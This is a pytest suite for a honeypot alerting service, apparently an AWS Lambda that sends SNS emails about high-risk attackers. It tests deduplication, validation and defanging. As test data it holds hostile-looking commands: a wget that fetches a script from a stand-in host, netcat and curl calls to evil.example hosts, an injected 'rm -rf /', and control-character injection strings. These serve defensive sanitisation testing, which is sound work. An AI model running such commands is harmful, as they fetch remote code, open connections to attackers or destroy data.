"""Tests for hp-alerter, against moto (DynamoDB) and a fake SNS client."""

from __future__ import annotations

import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path

import boto3
import pytest
from moto import mock_aws

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import handler

NOW = datetime(2026, 12, 1, 8, 18, 13, tzinfo=UTC)
IP = "203.0.113.45"
TOPIC = "arn:aws:sns:us-east-1:123456789012:hp-attack-alerts"

# The request in data contract section 7, as hp-decide sends it.
REQUEST = {
    "type": "high_risk_attacker",
    "ip": IP,
    "attacker_score": 85,
    "score_breakdown": {"worst_session": 55, "reputation": 30, "multi_sensor": 0},
    "session_id": "euw1-3f9a1c2b7d4e",
    "sensor": "euw1",
    "country": "NL",
    "techniques": ["T1105", "T1098.004"],
    "sample_commands": ["wget http://198.51.100.7/x.sh -O /tmp/x.sh"],
    "schema_version": 1,
}

# The body in data contract section 7.
CONTRACT_BODY = """\
High-risk attacker detected

IP:         203[.]0[.]113[.]45 (NL)
Score:      85/100  (worst session 55 + reputation 30 + multi-sensor 0)
Sensor:     euw1
Session:    euw1-3f9a1c2b7d4e
Techniques: T1105, T1098.004

Sample commands (attacker-controlled, defanged, do not run):
  wget hxxp://198[.]51[.]100[.]7/x.sh -O /tmp/x.sh

Blocklisted until 2026-12-08 08:18 UTC.

One email per IP per 24 hours. Details: Grafana, Honeypot: sessions.
"""


class FakeSNS:
    def __init__(self, fail=False):
        self.fail, self.messages = fail, []

    def publish(self, **kwargs):
        if self.fail:
            raise RuntimeError("SNS is down")
        self.messages.append(kwargs)
        return {"MessageId": "1"}


@pytest.fixture
def table(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
    monkeypatch.setattr(handler, "TOPIC_ARN", TOPIC)
    with mock_aws():
        handler._dynamodb = None
        db = boto3.resource("dynamodb")
        table = db.create_table(
            TableName="hp-attackers",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[{"AttributeName": "ip", "KeyType": "HASH"}],
            AttributeDefinitions=[{"AttributeName": "ip", "AttributeType": "S"}],
        )
        table.put_item(
            Item={
                "ip": IP,
                "kind": "attacker",
                "attacker_score": 85,
                "version": 3,
                "block_status": "active",
                "block_expires_at": "2026-12-08T08:18:12.100000Z",
            }
        )
        yield table
        handler._dynamodb = None


@pytest.fixture
def sns(monkeypatch):
    fake = FakeSNS()
    monkeypatch.setattr(handler, "_sns", fake)
    return fake


def item(table):
    return table.get_item(Key={"ip": IP})["Item"]


# --- Sending and deduplicating ----------------------------------------------


def test_the_contract_example_sends_the_contract_email(table, sns):
    assert handler.handler(dict(REQUEST), None, now=NOW) == {"sent": True}
    assert len(sns.messages) == 1
    message = sns.messages[0]
    assert message["TopicArn"] == TOPIC
    assert message["Subject"] == "[honeypot] High-risk attacker"
    assert message["Message"] == CONTRACT_BODY


def test_it_sets_only_alerted_at(table, sns):
    handler.handler(dict(REQUEST), None, now=NOW)
    stored = item(table)
    assert stored["alerted_at"] == "2026-12-01T08:18:13.000000Z"
    assert stored["version"] == 3  # the scorer's lock is left alone
    assert stored["block_status"] == "active"


def test_a_second_request_within_24_hours_sends_nothing(table, sns):
    handler.handler(dict(REQUEST), None, now=NOW)
    later = NOW + timedelta(hours=23, minutes=59)
    assert handler.handler(dict(REQUEST), None, now=later) == {
        "sent": False,
        "reason": "already_alerted",
    }
    assert len(sns.messages) == 1
    assert item(table)["alerted_at"] == "2026-12-01T08:18:13.000000Z"


def test_after_24_hours_it_alerts_again(table, sns):
    handler.handler(dict(REQUEST), None, now=NOW)
    later = NOW + timedelta(hours=24, seconds=1)
    assert handler.handler(dict(REQUEST), None, now=later) == {"sent": True}
    assert len(sns.messages) == 2
    assert item(table)["alerted_at"] == "2026-12-02T08:18:14.000000Z"


def test_an_unknown_attacker_raises_and_creates_nothing(table, sns):
    request = dict(REQUEST, ip="198.51.100.99")
    with pytest.raises(LookupError):
        handler.handler(request, None, now=NOW)
    assert sns.messages == []
    assert "Item" not in table.get_item(Key={"ip": "198.51.100.99"})


def test_a_failed_publish_undoes_the_claim_so_the_retry_sends(table, monkeypatch):
    monkeypatch.setattr(handler, "_sns", FakeSNS(fail=True))
    with pytest.raises(RuntimeError):
        handler.handler(dict(REQUEST), None, now=NOW)
    assert "alerted_at" not in item(table)

    retry = FakeSNS()
    monkeypatch.setattr(handler, "_sns", retry)
    assert handler.handler(dict(REQUEST), None, now=NOW + timedelta(minutes=1)) == {
        "sent": True
    }
    assert len(retry.messages) == 1


def test_a_failed_publish_restores_the_previous_alerted_at(table, monkeypatch):
    table.update_item(
        Key={"ip": IP},
        UpdateExpression="SET alerted_at = :old",
        ExpressionAttributeValues={":old": "2026-11-29T08:00:00.000000Z"},
    )
    monkeypatch.setattr(handler, "_sns", FakeSNS(fail=True))
    with pytest.raises(RuntimeError):
        handler.handler(dict(REQUEST), None, now=NOW)
    assert item(table)["alerted_at"] == "2026-11-29T08:00:00.000000Z"


# --- What the email says -----------------------------------------------------


def test_an_unverified_attacker_is_not_blocklisted(table, sns):
    table.update_item(
        Key={"ip": IP}, UpdateExpression="REMOVE block_status, block_expires_at"
    )
    handler.handler(dict(REQUEST), None, now=NOW)
    body = sns.messages[0]["Message"]
    assert "Not blocklisted: the session isn't verified." in body
    assert "Blocklisted until" not in body


def test_an_expired_block_is_not_shown_as_active(table, sns):
    table.update_item(
        Key={"ip": IP},
        UpdateExpression="SET block_expires_at = :past",
        ExpressionAttributeValues={":past": "2026-11-30T00:00:00.000000Z"},
    )
    handler.handler(dict(REQUEST), None, now=NOW)
    assert "Not blocklisted" in sns.messages[0]["Message"]


def test_attacker_text_never_reaches_the_subject_or_breaks_lines(table, sns):
    sneaky = "echo hi\r\nSubject: urgent\n\u202eexe.sh\x00\x1b[2J"
    handler.handler(dict(REQUEST, sample_commands=[sneaky]), None, now=NOW)
    message = sns.messages[0]
    assert message["Subject"] == "[honeypot] High-risk attacker"
    sample_lines = [
        line for line in message["Message"].splitlines() if line.startswith("  ")
    ]
    assert sample_lines == ["  echo hi Subject: urgent exe.sh [2J"]
    for character in ("\r", "\x00", "\x1b", "\u202e"):
        assert character not in message["Message"]


def test_samples_are_truncated_and_at_most_five(table, sns):
    long = "a" * 300
    samples = [long] + [f"cmd{i}" for i in range(10)]
    handler.handler(dict(REQUEST, sample_commands=samples), None, now=NOW)
    lines = [
        line
        for line in sns.messages[0]["Message"].splitlines()
        if line.startswith("  ")
    ]
    assert len(lines) == 5
    assert lines[0] == "  " + "a" * 200 + " [truncated]"


def test_bad_optional_fields_are_dropped_not_trusted(table, sns):
    request = dict(
        REQUEST,
        session_id="euw1-<b>x</b>",
        sensor="evil.example.com",
        country="Netherlands",
        techniques=["T1105", "T1105; rm -rf /", 7, "T9999.0001"],
        score_breakdown={"worst_session": "55", "reputation": 30},
        sample_commands="not a list",
    )
    handler.handler(request, None, now=NOW)
    body = sns.messages[0]["Message"]
    assert "IP:         203[.]0[.]113[.]45\n" in body  # no country
    assert "Score:      85/100\n" in body  # incomplete breakdown left out
    assert "Sensor:     unknown" in body
    assert "Session:    unknown" in body
    assert "Techniques: T1105\n" in body
    assert "No sample commands." in body
    for text in ("<b>", "evil", "Netherlands", "rm -rf"):
        assert text not in body


def test_an_empty_request_list_gives_none(table, sns):
    handler.handler(dict(REQUEST, techniques=[], sample_commands=[]), None, now=NOW)
    body = sns.messages[0]["Message"]
    assert "Techniques: none" in body
    assert "No sample commands." in body


# --- Bad requests -------------------------------------------------------------


@pytest.mark.parametrize(
    "change",
    [
        {"type": "something_else"},
        {"schema_version": 2},
        {"ip": "not-an-ip"},
        {"ip": None},
        {"attacker_score": 101},
        {"attacker_score": "85"},
        {"attacker_score": True},
    ],
)
def test_a_bad_request_raises_before_touching_anything(table, sns, change):
    with pytest.raises(handler.BadRequest):
        handler.handler(dict(REQUEST, **change), None, now=NOW)
    assert sns.messages == []
    assert "alerted_at" not in item(table)


def test_a_request_that_isnt_an_object_raises(table, sns):
    with pytest.raises(handler.BadRequest):
        handler.handler(["not", "a", "dict"], None, now=NOW)


def test_an_ipv6_attacker_is_matched_in_its_normal_form(table, sns):
    table.put_item(Item={"ip": "2001:db8::1", "kind": "attacker"})
    handler.handler(dict(REQUEST, ip="2001:DB8:0::1"), None, now=NOW)
    assert "IP:         2001:db8::1 (NL)" in sns.messages[0]["Message"]


# --- Defanging ----------------------------------------------------------------


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        (
            "wget http://198.51.100.7/x.sh -O /tmp/x.sh",
            "wget hxxp://198[.]51[.]100[.]7/x.sh -O /tmp/x.sh",
        ),
        (
            "curl -k HTTPS://evil.example.com/a.b",
            "curl -k hxxps://evil[.]example[.]com/a.b",
        ),
        ("ftp://files.example.net/x", "fxp://files[.]example[.]net/x"),
        ("http://1.2.3.4:8080/x", "hxxp://1[.]2[.]3[.]4:8080/x"),
        ("http://user:pw@evil.example.com/", "hxxp://user:pw@evil[.]example[.]com/"),
        ("ping 10.0.0.1", "ping 10[.]0[.]0[.]1"),
        ("nc evil.example.org 4444", "nc evil[.]example[.]org 4444"),
        ("mail root@evil.example.com", "mail root@evil[.]example[.]com"),
        ("chmod +x x.sh && ./x.sh", "chmod +x x.sh && ./x.sh"),
        ("tar xzf a.tar.gz", "tar xzf a.tar.gz"),
        ("cat /etc/ssh/sshd_config.d", "cat /etc/ssh/sshd_config.d"),
        ("python3 run.py", "python3 run.py"),
        ("version 1.2.3", "version 1.2.3"),
        ("uname -a", "uname -a"),
    ],
)
def test_defang(raw, expected):
    assert handler.defang(raw) == expected


def test_clean_ignores_non_strings():
    assert handler.clean(None) == ""
    assert handler.clean(42) == ""
